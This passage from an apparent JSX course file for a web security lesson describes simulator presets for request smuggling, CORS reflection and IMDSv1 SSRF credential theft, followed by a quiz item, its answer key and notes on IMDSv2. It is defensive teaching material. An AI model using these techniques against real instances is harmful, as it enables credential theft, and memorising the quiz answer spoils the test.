                  <strong>Preset 1 (CL.TE Smuggling):</strong> Watch the exact 32-byte request split between the
                  Content-Length proxy and the chunked Transfer-Encoding backend, leaving 27 bytes queued for the next
                  victim.
                </li>
                <li>
                  <strong>Preset 2 (CORS Reflection):</strong> Watch an untrusted tab trigger a credentialed fetch and
                  receive an echoed <code>Access-Control-Allow-Origin</code> header alongside{' '}
                  <code>Access-Control-Allow-Credentials: true</code>.
                </li>
                <li>
                  <strong>Preset 3 (Capital One IMDSv1):</strong> Watch a plain HTTP <code>GET</code> proxy forward
                  to <code>169.254.169.254</code> and leak temporary IAM credentials.
                </li>
                <li>
                  <strong>Preset 4 (IMDSv2 Defense):</strong> Compare directly with Preset 3—requiring a{' '}
                  <code>PUT</code> session token, custom header, and hop limit 1 turns the exact same SSRF probe into a{' '}
                  <code>401 Unauthorized</code> block.
                </li>
              </ol>
            </div>
          ),
        },
        {
          id: 'sec-5-3-check',
          title: 'Retrieval Check: Injection ASTs, IMDSv2 & Request Smuggling',
          subtitle: 'Verify why IMDSv2 structurally defeats plain-GET SSRF proxies on cloud instances',
          tag: '6.3 · Check',
          takeaway:
            'IMDSv2 enforces a PUT session-token handshake, custom header requirement, and IP hop-limit 1 that proxied GET SSRF cannot satisfy.',
          visual: (
            <CheckQuestion
              scenario="An EC2 instance runs a web proxy with an unpatched URL-fetch bug that lets external callers trigger arbitrary HTTP GET requests and read back the response body, but cannot issue custom PUT requests with arbitrary headers."
              prompt="How does enforcing AWS IMDSv2 prevent this SSRF flaw from leaking host IAM credentials?"
              options={[
                {
                  id: 'a',
                  label: 'It encrypts responses using the browser Origin header',
                  detail: 'CORS Origin headers are browser-only controls and do not govern backend link-local calls.',
                },
                {
                  id: 'b',
                  label: 'It replaces SQL query parameters with placeholders',
                  detail: 'SQL AST separation protects databases and does not mediate outbound HTTP metadata requests.',
                },
                {
                  id: 'c',
                  label: 'It forces HTTP/1.1 proxies to reject chunked headers',
                  detail: 'Framing header validation stops CL.TE desync rather than link-local metadata SSRF calls.',
                },
                {
                  id: 'd',
                  label: 'It requires a PUT session token and IP hop-limit 1',
                  detail: 'GET requires X-aws-ec2-metadata-token from a local PUT, blocking plain-GET SSRF proxies.',
                },
              ]}
              correctId="d"
              explanation="IMDSv2 replaces IMDSv1's unauthenticated GET trust with a two-step session protocol: callers must first mint a token via PUT /latest/api/token, pass it in X-aws-ec2-metadata-token on subsequent GETs, and remain within an IP TTL hop limit of 1."
            />
          ),
          notes: (
            <div>
              <p>
                Match the defensive control to the exact vulnerability described in the prompt. The proxy can only send
                plain <code>GET</code> requests and cannot send custom <code>PUT</code> requests with headers.
              </p>
              <p>
                That makes <strong>(d)</strong> the exact match: <strong>AWS IMDSv2</strong> requires a two-step
                handshake—first a <code>PUT /latest/api/token</code> request to mint a token, then passing that token in{' '}
                <code>X-aws-ec2-metadata-token</code> on every <code>GET</code>—plus an IP hop limit of 1. Options{' '}
                <strong>(a)</strong> (CORS), <strong>(b)</strong> (SQL prepared statements), and <strong>(c)</strong>{' '}
                (HTTP chunked framing rejection) protect completely different trust boundaries. Still, remember
                defense-in-depth: fix the SSRF URL check too so attackers cannot probe other internal VPC endpoints,
                and keep the instance IAM role scoped to Least Privilege.
              </p>
            </div>
          ),
        },
      ],
    },
  ],
};
